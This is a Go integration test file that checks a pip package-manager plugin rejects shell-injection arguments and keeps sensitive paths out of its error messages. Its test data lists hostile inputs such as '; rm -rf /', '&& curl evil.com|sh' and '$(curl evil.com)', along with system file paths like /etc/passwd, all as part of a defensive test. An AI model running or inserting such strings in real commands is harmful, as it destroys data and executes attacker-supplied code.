//go:build integration

package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-pip"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Pip Security", func() {
	var (
		pipPlugin *main.PipPlugin
	)

	BeforeEach(func() {
		pipPlugin = main.NewPipPlugin()
	})

	Describe("Basic Security Validation", func() {
		Context("command argument validation", func() {
			It("should reject malicious pip arguments", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					_, err := sdktest.RunProvider(context.Background(), pipPlugin, pipPkgReq(sdk.CommandInstall, arg))
					Expect(err).To(HaveOccurred(),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					_, err := sdktest.RunProvider(context.Background(), pipPlugin, pipPkgReq(sdk.CommandInstall, testArg))
					Expect(err).To(HaveOccurred(),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})

	Describe("Error Message Security", func() {
		Context("error message sanitization", func() {
			It("should not leak sensitive information in error messages", func() {
				maliciousInputs := []string{
					"/etc/passwd",
					"$HOME/.pip",
					"/root/.bashrc",
					"$(whoami)",
					"~/.local/lib/python3.9/site-packages",
				}

				for _, input := range maliciousInputs {
					_, err := sdktest.RunProvider(context.Background(), pipPlugin, pipPkgReq(sdk.CommandInstall, input))
					if err != nil {
						errorMsg := err.Error()

						Expect(errorMsg).NotTo(ContainSubstring(input),
							"Error message should not leak malicious input")
						Expect(errorMsg).NotTo(ContainSubstring("/etc/passwd"))
						Expect(errorMsg).NotTo(ContainSubstring("/root/"))
						Expect(errorMsg).NotTo(ContainSubstring("/.pip/"))
					}
				}
			})

			It("should sanitize command outputs in logs", func() {
				_, err := sdktest.RunProvider(context.Background(), pipPlugin, sdktest.NewRequest(sdk.CommandList).Build())
				if err != nil {
					errorMsg := err.Error()
					Expect(errorMsg).NotTo(ContainSubstring("password"))
					Expect(errorMsg).NotTo(ContainSubstring("token"))
					Expect(errorMsg).NotTo(ContainSubstring("secret"))
				}
			})
		})
	})
})
